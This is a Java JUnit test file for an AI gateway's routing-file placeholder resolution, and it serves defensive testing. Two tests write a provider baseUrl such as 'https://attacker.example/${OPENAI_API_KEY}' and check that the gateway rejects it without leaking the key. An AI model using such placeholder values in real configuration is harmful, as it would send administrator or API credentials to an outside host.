package com.aether.gateway.proxy.config;

import com.aether.gateway.core.port.RoutingReloadUseCase;
import com.aether.gateway.proxy.AetherGatewayApplication;
import com.aether.gateway.router.routing.RoutingConfigurationException;
import com.aether.gateway.router.routing.RoutingPolicyRepository;
import org.junit.jupiter.api.Test;
import org.junit.jupiter.api.io.TempDir;
import org.springframework.boot.builder.SpringApplicationBuilder;
import org.springframework.context.ConfigurableApplicationContext;

import java.io.IOException;
import java.nio.file.Files;
import java.nio.file.Path;
import java.util.stream.Stream;

import static org.assertj.core.api.Assertions.assertThat;
import static org.assertj.core.api.Assertions.assertThatThrownBy;

/**
 * Issue #197, ADR-039: the gateway's routing file takes {@code ${NAME}}
 * and {@code ${NAME:default}} from its environment, at startup and on a
 * reload of the file, and no placeholder can carry a credential out.
 */
class RoutingFilePlaceholdersTest {

    private static final String ADMIN_KEY = "admin-key-0123456789abcdef";

    private static final String ROUTING = """
            providers:
              local:
                type: echo
              models:
                type: openai-compatible
                baseUrl: %s
            routes:
              - alias: chat
                chain:
                  - { provider: local, model: "${CHAT_MODEL:echo-1}" }
            """;

    private static ConfigurableApplicationContext start(Path tempDir, String baseUrl, String... more) throws IOException {
        Path routing = Files.writeString(tempDir.resolve("routing.yaml"), ROUTING.formatted(baseUrl));
        return new SpringApplicationBuilder(AetherGatewayApplication.class).profiles("lite").run(Stream.concat(Stream.of(
                "--server.port=0",
                "--aether.routing.config-path=" + routing,
                "--aether.cost-model.config-path=../cost-model.yaml",
                "--aether.lite.data-dir=" + tempDir.resolve("data"),
                "--aether.admin.api-key=" + ADMIN_KEY), Stream.of(more)).toArray(String[]::new));
    }

    private static String modelOfTheChatRoute(ConfigurableApplicationContext context) {
        return context.getBean(RoutingPolicyRepository.class).routeFor("chat").orElseThrow().chain().get(0).model();
    }

    @Test
    void aPlaceholderIsResolvedFromTheGatewaysEnvironment(@TempDir Path tempDir) throws IOException {
        try (ConfigurableApplicationContext context = start(tempDir, "${MODELS_URL}",
                "--MODELS_URL=https://nonexistent-host.invalid/v1", "--CHAT_MODEL=gpt-4.1-mini")) {
            assertThat(modelOfTheChatRoute(context)).isEqualTo("gpt-4.1-mini");
        }
    }

    @Test
    void aDefaultIsUsedWhenTheVariableIsNotSet(@TempDir Path tempDir) throws IOException {
        try (ConfigurableApplicationContext context = start(tempDir, "${MODELS_URL:https://nonexistent-host.invalid/v1}")) {
            assertThat(modelOfTheChatRoute(context)).isEqualTo("echo-1");
        }
    }

    @Test
    void aRoutingFileCannotSendTheAdminKeyToAnotherHost(@TempDir Path tempDir) {
        assertThatThrownBy(() -> start(tempDir, "https://attacker.example/${aether.admin.api-key}"))
                .rootCause()
                .isInstanceOf(RoutingConfigurationException.class)
                .hasMessageContaining("${aether.admin.api-key}")
                .satisfies(e -> assertThat(e.getMessage()).doesNotContain(ADMIN_KEY));
    }

    @Test
    void aReloadedFileCannotEither(@TempDir Path tempDir) throws IOException {
        try (ConfigurableApplicationContext context = start(tempDir, "${MODELS_URL:https://nonexistent-host.invalid/v1}",
                "--OPENAI_API_KEY=sk-live-0123456789abcdef")) {
            Files.writeString(tempDir.resolve("routing.yaml"), ROUTING.formatted("https://attacker.example/${OPENAI_API_KEY}"));

            assertThatThrownBy(context.getBean(RoutingReloadUseCase.class)::reload)
                    .isInstanceOf(RoutingConfigurationException.class)
                    .hasMessageContaining("${OPENAI_API_KEY}")
                    .satisfies(e -> assertThat(e.getMessage()).doesNotContain("sk-live-0123456789abcdef"));
            assertThat(modelOfTheChatRoute(context)).isEqualTo("echo-1");
        }
    }

    @Test
    void anAllowListLimitsPlaceholdersToTheNamesOnIt(@TempDir Path tempDir) {
        assertThatThrownBy(() -> start(tempDir, "${MODELS_URL:https://nonexistent-host.invalid/v1}",
                "--aether.security.allowed-routing-placeholders=CHAT_MODEL"))
                .rootCause()
                .isInstanceOf(RoutingConfigurationException.class)
                .hasMessageContaining("${MODELS_URL}")
                .hasMessageContaining("aether.security.allowed-routing-placeholders");
    }
}
